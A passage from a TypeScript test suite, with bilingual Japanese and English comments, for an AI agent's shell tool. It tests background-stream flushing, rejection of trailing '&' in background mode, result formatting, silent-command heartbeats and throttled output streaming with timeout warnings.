        expectCompletedOnce(shellId);
      });

      it('transitions after the flush timeout when the stream never settles', async () => {
        //
        // 日本語
        // 固まったファイル記述子（fd。応答しないファイルシステムで flush 途中に停止）は 'finish'/'error' を発火しない。
        // 10 秒のタイマーが最後の砦。ヘルパーの setImmediate による flush を本物のまま保つため、タイマー関数だけを偽物にする。
        // A wedged fd (stuck mid-flush on an unresponsive filesystem) never
        // fires 'finish'/'error'; the 10s timer is the backstop. Only timer
        // functions are faked so the helper's setImmediate flush stays real.
        fakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
        const deferred = makeDeferredStream();
        const { shellId } = await startBackgroundAndExit(deferred);
        expect(registry.complete).not.toHaveBeenCalled();

        await vi.advanceTimersByTimeAsync(10_000);
        expectCompletedOnce(shellId);

        // 日本語: タイムアウト後に届いた finish で二重に発火してはならない。
        // The finish landing after the timeout must not double-fire.
        deferred.emit('finish');
        expect(registry.complete).toHaveBeenCalledTimes(1);
      });

      it('settles immediately when the stream was already destroyed by a write error', async () => {
        //
        // 日本語
        // autoDestroy: 以前の EIO/ENOSPC 書き込みエラーでストリームは破棄済み。`.end()` は黙って何もせずイベントも来ないので、
        // 待つと遷移（と /tasks や sidecar の読み手）がタイムアウトまで丸ごと止まってしまう。
        // autoDestroy: an earlier EIO/ENOSPC write error destroyed the stream;
        // `.end()` is a silent no-op and no event fires, so waiting would stall
        // the transition (and /tasks, sidecar readers) for the full timeout.
        const deferred = { ...makeDeferredStream(), destroyed: true };
        const { shellId } = await startBackgroundAndExit(deferred, {
          expectFlushRequested: false,
        });

        expectCompletedOnce(shellId);
        // 日本語: 死んだストリームにはそもそも flush を要求しない。
        // The dead stream is not asked to flush at all.
        expect(deferred.end).not.toHaveBeenCalled();
      });

      it('settles immediately when the stream has already finished flushing', async () => {
        //
        // 日本語
        // writableFinished: すべてのバイトが fd に届き、'finish' も発火済み。
        // （writableEnded ではない: それは flush 途中でも既に true であり、まさにこれらのテストが守る時間帯である。）
        // writableFinished: every byte reached the fd and 'finish' already
        // fired. (Not writableEnded: that is already true mid-flush, the very
        // window these tests protect.)
        const deferred = { ...makeDeferredStream(), writableFinished: true };
        const { shellId } = await startBackgroundAndExit(deferred, {
          expectFlushRequested: false,
        });

        expectCompletedOnce(shellId);
        expect(deferred.end).not.toHaveBeenCalled();
      });

      it('still waits when the stream has ended but not yet finished flushing', async () => {
        //
        // 日本語
        // writableEnded は `.end()` の時点で true になるが、バイトはまだ libuv（Node.js の非同期 I/O ライブラリ）の
        // キューに残っていることがある。ここで決着させるのはまさにログ切れの時間帯。
        // writableEnded flips on `.end()` while bytes can still sit in the
        // libuv queue; settling here is exactly the truncation window.
        const deferred = {
          ...makeDeferredStream(),
          writableEnded: true,
          writableFinished: false,
        };
        const { shellId } = await startBackgroundAndExit(deferred);

        // Mid-flush: the transition is still held…
        // 日本語: flush 途中: 遷移はまだ保留…
        expect(registry.complete).not.toHaveBeenCalled();

        // …until the flush actually completes.
        // 日本語: …flush が実際に完了するまで。
        deferred.emit('finish');
        expectCompletedOnce(shellId);
      });

      it('disarms the flush timer when stream.end() throws synchronously', async () => {
        //
        // 日本語
        // catch 経路はすぐに決着させるが、設定済みのタイマーも解除しなければならない。そうしないと 10 秒後に
        // 紛らわしい flush タイムアウトの警告がログに出る。
        // The catch path settles immediately but must also clear the armed
        // timer, or 10s later it logs a misleading flush-timeout warning.
        fakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
        const deferred = makeDeferredStream();
        deferred.end.mockImplementation(() => {
          throw new Error('EBADF: bad file descriptor, close');
        });
        const { shellId } = await startBackgroundAndExit(deferred);

        // Settled via the catch path, immediately.
        // 日本語: catch 経路を通って即座に決着した。
        expectCompletedOnce(shellId);
        expect(mockDebugLogger.warn).toHaveBeenCalledWith(
          expect.stringContaining('closing output stream on settle threw'),
        );

        // The timer is gone: advancing past the timeout fires and logs nothing.
        // 日本語: タイマーは消えている: タイムアウトを過ぎても何も発火せずログも出ない。
        await vi.advanceTimersByTimeAsync(10_000);
        expect(registry.complete).toHaveBeenCalledTimes(1);
        expect(mockDebugLogger.warn).not.toHaveBeenCalledWith(
          expect.stringContaining('flush timed out'),
        );
      });
    });

    // 【補足】バックグラウンド実行では `&` を末尾に付けてはいけない（is_background で管理するため）。
    // `&` を付けるとシェルが即終了し、プロセスがレジストリの管理外に逃げてしまう。bash -c / sh -c の中身も検査する。
    it.each([
      [
        'rejects a bare trailing & in managed background mode',
        'node server.js &',
      ],
      [
        'rejects wrapped bash commands whose stripped payload ends with bare &',
        'bash -c "node server.js &"',
      ],
      [
        'rejects wrapped sh commands whose stripped payload ends with bare &',
        "sh -c 'npm run dev &'",
      ],
    ])('%s', async (_title, command) => {
      expect(() => build(command, { is_background: true })).toThrow(
        'Background shell commands must not end with a bare "&". Remove the trailing "&" and rely on is_background: true instead.',
      );
      expect(mockShellExecutionService).not.toHaveBeenCalled();
    });

    // 【補足】末尾コメントの除去は従来どおりで、コメントの後ろの行にある & は（検証上）問題にしないことを確認。
    it('keeps pre-existing comment trimming behavior for managed background validation', async () => {
      const invocation = build('echo ok # note\nsleep 5 &', {
        is_background: true,
      });

      expect(invocation).toBeDefined();
    });

    // 【補足】`&&`、エスケープされた `\&`、引用符内・コマンド置換内の `&` は「末尾の裸の &」ではないので許可され、
    // コマンドが変更されずにそのまま spawn されることを確認。
    it.each([
      [
        'preserves a trailing && (logical AND would be syntactically broken otherwise)',
        'npm run dev &&',
      ],
      ['preserves an escaped trailing \\& (literal &)', 'echo foo \\&'],
      ['preserves quoted trailing ampersands', `printf '&'`],
      [
        'preserves ampersands inside double-quoted script arguments',
        `node -e "console.log('&')"`,
      ],
      [
        'preserves ampersands inside command substitutions',
        `echo $(printf '&')`,
      ],
      [
        'preserves shell wrapper environment and flags during background execution',
        `FOO=bar bash -e -c 'echo "$FOO"; sleep 10'`,
      ],
    ])('%s', async (_title, command) => {
      await runBg(command);
      expectSpawned(command, { background: true });
    });

    // 【補足】ユーザーが会話ターンをキャンセルしても、バックグラウンドのプロセスは止めないことを確認。
    it('does not forward the turn signal into the background shell', async () => {
      //
      // 日本語
      // ターンをキャンセルしても、意図的にバックグラウンド化した開発サーバーやファイル監視を殺してはならない。
      // サービスにはエントリ専用の AbortController（のシグナル）が渡される。
      // Cancelling the turn must not kill an intentionally backgrounded dev
      // server / watcher: the service gets the entry's own controller.
      const turnAc = new AbortController();
      await build('npm run dev', { is_background: true }).execute(
        turnAc.signal,
      );
      const passedSignal = mockShellExecutionService.mock.calls[0][3];
      expect(passedSignal).not.toBe(turnAc.signal);
      turnAc.abort();
      expect(passedSignal.aborted).toBe(false);
    });

    // 【補足】ここから: フォアグラウンド実行の基本的な結果整形・エラー処理のテスト。
    it('should not add ampersand when is_background is false', async () => {
      await runFg('npm test', { pid: 54321 });

      // Foreground commands should not be wrapped with pgrep
      // 日本語: フォアグラウンドのコマンドは pgrep で包まない
      expectSpawned('npm test');
    });

    // 【補足】ユーザーキャンセル時は interruptedBeforeCompletion を true にし、キャンセル前の出力も含めることを確認。
    it('marks a user-cancelled command as interrupted before completion', async () => {
      const result = await runFg('npm test', {
        output: 'start',
        exitCode: null,
        signal: 15,
        aborted: true,
      });

      //
      // 日本語
      // ツールは例外を投げずに結果を返すので、スケジューラ（CoreToolScheduler）は殺されたコマンドを
      // 完了済みと報告しないためにこの印を必要とする。
      // The tool returns (rather than throws), so the scheduler needs this
      // signal to avoid reporting a killed command as already completed.
      expect(result.interruptedBeforeCompletion).toBe(true);
      expect(String(result.llmContent)).toContain(
        'Command was cancelled by user before it could complete.',
      );
      //
      // 日本語
      // 既に実行された分の出力は中断の記録の一部であり、キャンセル時に捨ててよい詳細ではない。
      // What already ran is part of the interrupted account, not a detail the
      // cancellation may drop.
      expect(String(result.llmContent)).toContain(
        'Below is the output before it was cancelled:\nstart',
      );
    });

    it('does not mark a completed command as interrupted', async () => {
      const result = await runFg('npm test', { output: 'done', exitCode: 0 });

      expect(result.interruptedBeforeCompletion).toBeUndefined();
    });

    it('preserves shell wrapper environment and flags during foreground execution', async () => {
      const command = `FOO=bar bash -e -c 'echo "$FOO"; false; echo bad'`;
      await runFg(command);

      expectSpawned(command);
    });

    it('should use the provided directory as cwd', async () => {
      (mockConfig.getWorkspaceContext as Mock).mockReturnValue(
        createMockWorkspaceContext('/test/dir'),
      );
      await runFg('ls', {}, { directory: '/test/dir/subdir' });

      // Foreground commands should not be wrapped with pgrep
      // 日本語: フォアグラウンドのコマンドは pgrep で包まない
      expectSpawned('ls', { cwd: '/test/dir/subdir' });
    });

    it('should not wrap command on windows', async () => {
      vi.mocked(os.platform).mockReturnValue('win32');
      await runFg('dir', { output: '' });
      expectSpawned('dir', { cwd: '/test/dir' });
    });

    // 【補足】成果物（ファイル）を作った可能性のある成功コマンドの後、LLM 向けの内容にだけ
    // record_artifact ツールを呼ぶよう促す文言を付けることを確認（ユーザー表示には出さない）。
    // 以降のテストで、記録無効時・読み取り専用コマンド・失敗時には促さないことを確認する。
    it('asks the model to record deliverable files after a successful command', async () => {
      const result = await runFg('python rewrite.py', {
        output: 'wrote orders.csv',
        exitCode: 0,
      });

      expect(result.llmContent).toContain('call record_artifact');
      expect(result.llmContent).toContain('workspacePath');
      expect(result.returnDisplay).toMatchObject({
        text: 'wrote orders.csv',
      });
      expect(
        (result.returnDisplay as { text?: string }).text ?? '',
      ).not.toContain('record_artifact');
    });

    it('does not ask for record_artifact when recording is disabled', async () => {
      vi.mocked(mockConfig.isRecordArtifactEnabled).mockReturnValue(false);

      const result = await runFg('python rewrite.py', {
        output: 'wrote orders.csv',
        exitCode: 0,
      });

      expect(String(result.llmContent)).not.toContain('record_artifact');
    });

    it('does not ask for record_artifact after a read-only command', async () => {
      const result = await runFg('ls', { output: 'orders.csv', exitCode: 0 });

      expect(String(result.llmContent)).not.toContain('record_artifact');
    });

    it('does not ask for record_artifact when the command exits non-zero', async () => {
      const result = await runFg('python rewrite.py', {
        exitCode: 2,
        output: 'err',
      });

      expect(result.error?.message ?? '').not.toContain('record_artifact');
    });

    it('does not ask for record_artifact when the command fails', async () => {
      const result = await runFg('python rewrite.py', {
        error: new Error('boom'),
        exitCode: 1,
        output: 'err',
      });

      expect(result.error?.message ?? '').not.toContain('record_artifact');
      expect(String(result.llmContent)).not.toContain('record_artifact');
    });

    // 【補足】エラー時のメッセージ整形と、LLM に返す結果テキストの固定フォーマット（Command/Directory/Output/...）を確認。
    it('should format error messages correctly', async () => {
      const error = new Error('wrapped command failed');
      const result = await runFg('user-command', {
        error,
        exitCode: 1,
        output: 'err',
      });
      expectText(
        result.llmContent,
        ['Execution Error: wrapped command failed'],
        ['pgrep'],
      );
    });

    it('labels the output as combined streams apart from the execution error', async () => {
      const result = await runFg('node probe.cjs', {
        output: 'EXPECTED_FAILURE',
        exitCode: 7,
      });

      expect(result.llmContent).toBe(
        [
          'Command: node probe.cjs',
          'Directory: (root)',
          'Output (stdout and stderr combined): EXPECTED_FAILURE',
          'Execution Error: (none)',
          'Exit Code: 7',
          'Signal: (none)',
          'Process Group PGID: 12345',
        ].join('\n'),
      );
    });

    it('should return a SHELL_EXECUTE_ERROR for a command failure', async () => {
      const error = new Error('command failed');
      const result = await runFg('user-command', { error, exitCode: 1 });

      expect(result.error).toBeDefined();
      expect(result.error?.type).toBe(ToolErrorType.SHELL_EXECUTE_ERROR);
      expect(result.error?.message).toBe('command failed');
    });

    // 【補足】PTY 書き込み上限（QWEN_PTY_WRITE_LIMIT）で失敗した場合も、上限内で取得できた出力をエラーメッセージに含めることを確認。
    it('keeps bounded captured output in the model-facing QWEN_PTY_WRITE_LIMIT failure', async () => {
      const code = 'QWEN_PTY_WRITE_LIMIT';
      const result = await runFg('user-command', {
        error: Object.assign(new Error('resource limit reached'), { code }),
        exitCode: null,
        signal: null,
        output: 'captured-output-marker',
      });
      expect(result.error?.type).toBe(ToolErrorType.SHELL_EXECUTE_ERROR);
      expect(result.error?.message).toContain('captured-output-marker');
      expect(result.error?.message).toBe(result.llmContent);
    });

    it('should throw an error for invalid parameters', async () => {
      expect(() => build('')).toThrow('Command cannot be empty.');
    });

    it('should throw an error for invalid directory', async () => {
      expect(() => build('ls', { directory: 'nonexistent' })).toThrow(
        'Directory must be an absolute path.',
      );
    });

    // 【補足】出力のない（静かな）コマンドの実行中に、UI へ定期的に「まだ実行中」の進捗（shell_progress）を送る
    // ハートビート機能のテスト。既定間隔は 10 秒（DEFAULT_SHELL_HEARTBEAT_INTERVAL_MS）。
    // 偽タイマーで時間を進め、updateOutput に送られたハートビートの回数と内容を検証する。
    describe('Silent-command heartbeat', () => {
      let updateOutputMock: Mock;
      beforeEach(() => {
        vi.useFakeTimers({
          toFake: [
            'Date',
            'performance',
            'setTimeout',
            'clearTimeout',
            'setInterval',
            'clearInterval',
          ],
        });
        updateOutputMock = vi.fn();
      });
      afterEach(() => {
        vi.useRealTimers();
      });

      const start = (command: string, params: Partial<ShellToolParams> = {}) =>
        build(command, params).execute(mockAbortSignal, updateOutputMock);

      const heartbeats = () =>
        updateOutputMock.mock.calls
          .map(([arg]) => arg)
          .filter(
            (arg) =>
              typeof arg === 'object' &&
              arg !== null &&
              (arg as { type?: string }).type === 'shell_progress',
          );

      it('emits a heartbeat per silent interval with elapsed and effective timeout', async () => {
        const promise = start('quiet-soak-test');
        // Let execute() reach the post-spawn heartbeat setup.
        // 日本語: execute() が spawn 後のハートビート設定まで進むのを待つ。
        await vi.advanceTimersByTimeAsync(0);

        await vi.advanceTimersByTimeAsync(10_000);
        expect(heartbeats()).toHaveLength(1);
        await vi.advanceTimersByTimeAsync(10_000);
        expect(heartbeats()).toHaveLength(2);

        const [first, second] = heartbeats() as Array<Record<string, unknown>>;
        expect(first).toMatchObject({
          type: 'shell_progress',
          elapsedMs: 10_000,
          timeoutMs: 120_000,
        });
        // 日本語: まだ出力がない → lastOutputAgeMs も統計も付かない。
        // No output yet → no lastOutputAgeMs, no stats.
        expect(first).not.toHaveProperty('lastOutputAgeMs');
        expect(first).not.toHaveProperty('totalLines');
        expect(first).not.toHaveProperty('totalBytes');
        expect(second['elapsedMs']).toBe(20_000);

        await settle(promise);
      });

      // 【補足】出力が継続的に届いている間はハートビート不要（表示が更新されている）なので送らないことを確認。
      it('stays silent while output keeps the display fresh', async () => {
        const promise = start('npm test');
        await vi.advanceTimersByTimeAsync(0);

        for (let i = 0; i < 4; i++) {
          await vi.advanceTimersByTimeAsync(5_000);
          mockShellOutputCallback({ type: 'data', chunk: `line ${i}` });
        }

        expect(heartbeats()).toHaveLength(0);

        await settle(promise);
      });

      it('reports lastOutputAgeMs once output has been seen', async () => {
        const promise = start('npm test');
        await vi.advanceTimersByTimeAsync(0);

        mockShellOutputCallback({ type: 'data', chunk: 'starting...' });
        await vi.advanceTimersByTimeAsync(20_000);

        const beats = heartbeats() as Array<Record<string, unknown>>;
        expect(beats.length).toBeGreaterThan(0);
        expect(beats.at(-1)!['lastOutputAgeMs']).toBe(20_000);

        await settle(promise);
      });

      // 【補足】間隔 0 でハートビートを無効化できること、設定値の間隔が使われることを確認。
      it('is disabled by heartbeatIntervalMs: 0', async () => {
        (mockConfig.getShellHeartbeatIntervalMs as Mock).mockReturnValue(0);
        const promise = start('quiet-soak-test');
        await vi.advanceTimersByTimeAsync(30_000);

        expect(heartbeats()).toHaveLength(0);

        await settle(promise);
      });

      it('honours a configured interval', async () => {
        (mockConfig.getShellHeartbeatIntervalMs as Mock).mockReturnValue(5_000);
        const promise = start('quiet-soak-test');
        await vi.advanceTimersByTimeAsync(0);

        await vi.advanceTimersByTimeAsync(5_000);
        expect(heartbeats()).toHaveLength(1);

        await settle(promise);
      });

      // 【補足】中断や完了の後はハートビートが止まる（タイマーのリークがない）ことを確認。
      it('stops on abort before the process settles', async () => {
        const abortController = new AbortController();
        const promise = build('quiet-soak-test').execute(
          abortController.signal,
          updateOutputMock,
        );
        await vi.advanceTimersByTimeAsync(10_000);
        expect(heartbeats()).toHaveLength(1);

        abortController.abort();
        await vi.advanceTimersByTimeAsync(30_000);
        expect(heartbeats()).toHaveLength(1);

        await settle(promise, { exitCode: null, signal: 15, aborted: true });
      });

      it('stops once the command settles', async () => {
        const promise = start('quiet-soak-test');
        await vi.advanceTimersByTimeAsync(10_000);
        expect(heartbeats()).toHaveLength(1);

        await settle(promise);

        await vi.advanceTimersByTimeAsync(30_000);
        expect(heartbeats()).toHaveLength(1);
      });

      // 【補足】AnsiOutput（PTY）経由の出力でも行数・バイト数の統計が付くことを確認。
      it('carries output stats on the AnsiOutput path', async () => {
        const promise = start('ansi-soak-test');
        await vi.advanceTimersByTimeAsync(0);

        mockShellOutputCallback({ type: 'data', chunk: ansiChunk('hello') });
        await vi.advanceTimersByTimeAsync(20_000);

        const beats = heartbeats() as Array<Record<string, unknown>>;
        expect(beats.length).toBeGreaterThan(0);
        expect(beats.at(-1)).toMatchObject({
          totalLines: 1,
          totalBytes: 5,
        });

        await settle(promise);
      });
    });

    // 【補足】実行中の出力を updateOutput コールバック経由で UI へストリーミングする処理のテスト。
    // 出力の更新は OUTPUT_UPDATE_INTERVAL_MS（1 秒）ごとに間引かれる。Ctrl+B による昇格もここで扱う。
    describe('Streaming to `updateOutput`', () => {
      let updateOutputMock: Mock;
      beforeEach(() => {
        vi.useFakeTimers({ toFake: ['Date', 'setTimeout', 'clearTimeout'] });
        updateOutputMock = vi.fn();
      });
      afterEach(() => {
        vi.useRealTimers();
      });

      const start = (command: string, params: Partial<ShellToolParams> = {}) =>
        build(command, params).execute(mockAbortSignal, updateOutputMock);

      /** Starts a 20s-timeout foreground run wired for Ctrl+B promotion. （タイムアウト 20 秒で、Ctrl+B による昇格が可能なフォアグラウンド実行を開始する。） */
      // 【補足】canPromote は「今昇格できるか」を返す関数。UI が昇格操作を受け付けられない（曖昧な）状態だと false になる。
      const startPromotable = (
        command: string,
        setPromoteAc: Mock,
        canPromote: () => boolean,
        signal = mockAbortSignal,
      ) =>
        (build(command, { timeout: 20_000 }) as ShellToolInvocation).execute(
          signal,
          updateOutputMock,
          undefined,
          undefined,
          setPromoteAc,
          canPromote,
        );

      /** startPromotable, asserting the promote controller is handed out a tick later. （startPromotable を実行し、1 tick 後に昇格コントローラが渡されることを検証する。） */
      const startArmed = async (
        command: string,
        canPromote: () => boolean = () => true,
      ) => {
        const setPromoteAbortController = vi.fn();
        const promise = startPromotable(
          command,
          setPromoteAbortController,
          canPromote,
        );
        await Promise.resolve();
        expect(setPromoteAbortController).toHaveBeenCalledOnce();
        return { promise };
      };

      /** Asserts the update count and, with `last`, the latest update. （更新回数と、`last` を渡した場合は最新の更新内容を検証する。） */
      const expectUpdates = (times: number, last?: unknown) => {
        expect(updateOutputMock).toHaveBeenCalledTimes(times);
        if (last !== undefined) {
          expect(updateOutputMock).toHaveBeenLastCalledWith(last);
        }
      };

      /** Emits a data chunk. （データチャンクを 1 つ流す。） */
      const emit = (chunk: string | AnsiOutput) =>
        mockShellOutputCallback({ type: 'data', chunk });

      // 【補足】バイナリ出力を検出したら即座にその旨を表示し、受信バイト数の進捗表示は間引く（throttle）ことを確認。
      it('should immediately show binary detection message and throttle progress', async () => {
        const promise = start('cat img');

        mockShellOutputCallback({ type: 'binary_detected' });
        expect(updateOutputMock).toHaveBeenCalledOnce();
        expect(updateOutputMock).toHaveBeenCalledWith(
          '[Binary output detected. Halting stream...]',
        );

        const progress = (bytesReceived: number) =>
          mockShellOutputCallback({ type: 'binary_progress', bytesReceived });
        progress(1024);
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // 日本語: 間引き間隔を過ぎた後の「2 回目」の進捗イベントで、最新の内容が出力される。
        // Past the throttle interval, a SECOND progress event flushes the latest.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        progress(2048);
        expectUpdates(2, '[Receiving binary output... 2.0 KB received]');

        await settle(promise);
      });

      // 【補足】テキスト出力の間引き方式の確認。最初のチャンクは即時（leading edge）、窓内の後続は抑制し、
      // 窓の終わりに最新の内容を 1 回だけ出す（trailing flush）。
      it('should throttle live text updates while preserving the latest output', async () => {
        const promise = start('npm test');

        // 日本語: 先頭（leading edge）は即時に発火し、次のチャンクは抑制される。
        // Leading edge fires immediately; the next chunk is suppressed.
        emit('line 1');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        expect(updateOutputMock).toHaveBeenLastCalledWith('line 1');
        emit('line 2');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // 日本語: 末尾の flush で 'line 2' が出る。
        // The trailing flush emits 'line 2'.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        expectUpdates(2, 'line 2');

        // 日本語: 再び窓を過ぎたので、次のチャンクは即時に発火する。
        // Past the window again, the next chunk fires immediately.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        emit('line 3');
        expectUpdates(3, 'line 3');

        await settle(promise, { output: 'line 1\nline 2\nline 3' });
      });

      // 【補足】出力が止まっても、抑制された最後のチャンクが失われず表示されることを確認。
      it('should flush the last suppressed text chunk when the command goes quiet', async () => {
        const promise = start('long-running-cmd');

        // 日本語: 先頭で発火した後、間引き窓内のチャンクが抑制される。
        // Leading edge, then a chunk suppressed within the throttle window.
        emit('progress: 0%');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        emit('progress: 50%');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // 日本語: 末尾の flush が、抑制された最新のチャンクで発火する。
        // The trailing flush fires with the latest suppressed chunk.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        expectUpdates(2, 'progress: 50%');

        await settle(promise, { output: 'progress: 50%' });
      });

      it('should coalesce 3+ rapid text chunks within a window into a single trailing flush', async () => {
        //
        // 日本語
        // 退行防止: 先頭の後、窓内のチャンクはいくつあっても最新テキストの「1 回」の末尾 flush にまとめられる。
        // チャンクごとに再スケジュールするのは無駄で、flush が元の窓より後ろへずれる可能性もある。
        // Regression: after the leading edge, any number of chunks in a window
        // collapse into ONE trailing flush of the latest text; rescheduling per
        // chunk is wasteful and could push the flush past the original window.
        const promise = start('streaming-cmd');

        emit('chunk 1');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        expect(updateOutputMock).toHaveBeenLastCalledWith('chunk 1');

        // 日本語: 立て続けの 3 チャンク: どれも同期的には発火せず、flush もまだ。
        // Three rapid chunks: none fires synchronously, nor the flush yet.
        await vi.advanceTimersByTimeAsync(50);
        emit('chunk 2');
        await vi.advanceTimersByTimeAsync(50);
        emit('chunk 3');
        await vi.advanceTimersByTimeAsync(50);
        emit('chunk 4');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // 日本語: 1 回だけの末尾 flush が「最新の」チャンクで発火する。
        // The single trailing flush fires once with the LATEST chunk.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        expectUpdates(2, 'chunk 4');

        await settle(promise, { output: 'chunk 1chunk 2chunk 3chunk 4' });
      });

      it('should cancel a pending trailing flush when the command completes', async () => {
        //
        // 日本語
        // 決着時に保留中の末尾 flush は必ずキャンセルしなければならない。そうしないと `execute()` が返った後に発火し、
        // 古い `cumulativeOutput` に基づく幽霊の updateOutput が、既に次へ進んだ利用側と競合する。
        // A trailing flush pending at settle MUST be cancelled, or it fires
        // after `execute()` returns: a phantom updateOutput against stale
        // `cumulativeOutput`, racing a consumer that has moved on.
        const promise = start('quick-cmd');

        emit('first');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        emit('second');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // 日本語: 間引き窓が過ぎる「前に」resolve する。
        // Resolve BEFORE the throttle window elapses.
        await settle(promise, { output: 'first\nsecond' });

        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS * 2);
        expect(updateOutputMock).toHaveBeenCalledOnce();
      });

      it('should not fire a duplicate trailing flush after a leading-edge update', async () => {
        //
        // 日本語
        // `doUpdate()` は保留中の末尾 flush をキャンセルする唯一の箇所なので、先頭での更新が重複を漏らすことはない。
        // 端から端までの確認: 抑制 → flush → 先頭 → 抑制 → flush で重複がないこと。
        // `doUpdate()` is the single point cancelling a pending trailing flush,
        // so a leading-edge update never lets a duplicate escape. End-to-end:
        // suppress → flush → leading edge → suppress → flush, no duplicates.
        const promise = start('multi-window-cmd');

        // 日本語: 窓 1: 先頭で 'a'、次に 'b' が抑制されて flush される。
        // Window 1: leading-edge 'a', then 'b' suppressed and flushed.
        emit('a');
        expectUpdates(1, 'a');
        await vi.advanceTimersByTimeAsync(100);
        emit('b');
        expect(updateOutputMock).toHaveBeenCalledTimes(1);
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS);
        expectUpdates(2, 'b');

        //
        // 日本語
        // 窓 2: 'c' が先頭を取る。将来のタイマーのキャンセル漏れがあれば、下で重複として現れる。
        // Window 2: 'c' takes the leading edge; a failure to cancel a future
        // timer would show up as duplicates below.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        emit('c');
        expectUpdates(3, 'c');
        await vi.advanceTimersByTimeAsync(50);
        emit('d');
        expect(updateOutputMock).toHaveBeenCalledTimes(3);
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS);
        expectUpdates(4, 'd');

        // 日本語: 長い無出力期間: ゾンビタイマーによる遅れた更新がないこと。
        // A long quiet period: no late updates from zombie timers.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS * 5);
        expect(updateOutputMock).toHaveBeenCalledTimes(4);

        await settle(promise, { output: 'abcd' });
      });

      it('should cancel a pending trailing flush when the abort signal fires', async () => {
        //
        // 日本語
        // flush 保留中のキャンセル（またはタイムアウト）ではタイマーを解除しなければならない。
        // そうしないと、結果が `aborted: true` で決着する前に古いフレームが一瞬表示される。
        // A cancel (or timeout) with a flush pending must cancel the timer,
        // or a stale frame flashes before the result settles `aborted: true`.
        const ac = new AbortController();
        const promise = build('sleep 1').execute(ac.signal, updateOutputMock);

        emit('partial');
        expect(updateOutputMock).toHaveBeenCalledOnce();
        emit('more partial');
        expect(updateOutputMock).toHaveBeenCalledOnce();

        // 日本語: 中断はタイマーを同期的にキャンセルする。
        // Abort cancels the timer synchronously.
        ac.abort();
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS * 2);
        expect(updateOutputMock).toHaveBeenCalledOnce();

        await settle(promise, {
          output: 'partial',
          exitCode: null,
          signal: 15,
          aborted: true,
        });

        // 日本語: 決着してさらに時間が経っても、遅れた更新はない。
        // Even after settle + further time, no late update.
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS * 2);
        expect(updateOutputMock).toHaveBeenCalledOnce();
      });

      // 【補足】ここから: タイムアウト直前の警告（「まもなくタイムアウト。Ctrl+B でバックグラウンドへ」）のテスト。
      // timeout 20 秒の場合、残り 15 秒（開始 5 秒後）で警告が出る想定。後続の出力にも警告が付き続ける。
      it('should warn shortly before a foreground command times out', async () => {
        const { promise } = await startArmed('slow-build');

        await vi.advanceTimersByTimeAsync(4_999);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await vi.advanceTimersByTimeAsync(1);
        expect(updateOutputMock).toHaveBeenCalledOnce();
        for (const text of ['about to time out', 'Ctrl+B']) {
          expect(updateOutputMock).toHaveBeenLastCalledWith(
            expect.stringContaining(text),
          );
        }

        emit('still running');
        await vi.advanceTimersByTimeAsync(OUTPUT_UPDATE_INTERVAL_MS + 1);
        expect(updateOutputMock).toHaveBeenCalledTimes(2);
        for (const text of ['still running', 'Ctrl+B']) {
          expect(updateOutputMock).toHaveBeenLastCalledWith(
            expect.stringContaining(text),
          );
        }

        await settle(promise, { output: 'still running' });
      });

      // 【補足】PTY（ANSI）出力の場合、警告は赤字太字の行として末尾に追加されることを確認。
      it('should append the foreground timeout warning to ANSI output', async () => {
        const { promise } = await startArmed('ansi-slow-build');

        emit(ansiChunk('still running'));
        expect(updateOutputMock).toHaveBeenCalledOnce();

        await vi.advanceTimersByTimeAsync(5_000);

        expect(updateOutputMock).toHaveBeenCalledTimes(2);
        const warningFrame = updateOutputMock.mock.calls.at(-1)?.[0] as {
          ansiOutput: AnsiOutput;
        };
        expect(warningFrame.ansiOutput.at(-1)?.[0]).toMatchObject({
          text: expect.stringContaining('about to time out'),
          bold: true,
          fg: '#ff5555',
        });

        await settle(promise, { output: 'still running' });
      });

      // 【補足】昇格できない（canPromote が false）状況では、Ctrl+B を案内する警告を出さないことを確認。
      it('should not show the Ctrl+B warning when promotion is ambiguous', async () => {
        const { promise } = await startArmed(
          'ambiguous-slow-build',
          () => false,
        );

        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, { output: 'done' });
      });

      // 【補足】タイマー発火の直前に昇格不可になった場合、古い警告を出さないことを確認（発火時に再判定する）。
      it('should suppress a stale Ctrl+B warning if promotion becomes ambiguous before the timer fires', async () => {
        let canPromote = true;
        const { promise } = await startArmed(
          'stale-warning-slow-build',
          () => canPromote,
        );

        await vi.advanceTimersByTimeAsync(4_999);
        canPromote = false;
        await vi.advanceTimersByTimeAsync(1);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, { output: 'done' });
      });

      // 【補足】spawn に時間がかかっても、警告のタイミングは実行開始からの実時間で計算されることを確認。
      it('schedules the warning against the real timeout clock', async () => {
        mockShellExecutionService.mockImplementationOnce(
          (_cmd, _cwd, callback) => {
            mockShellOutputCallback = callback;
            vi.advanceTimersByTime(6_000);
            return {
              pid: 12345,
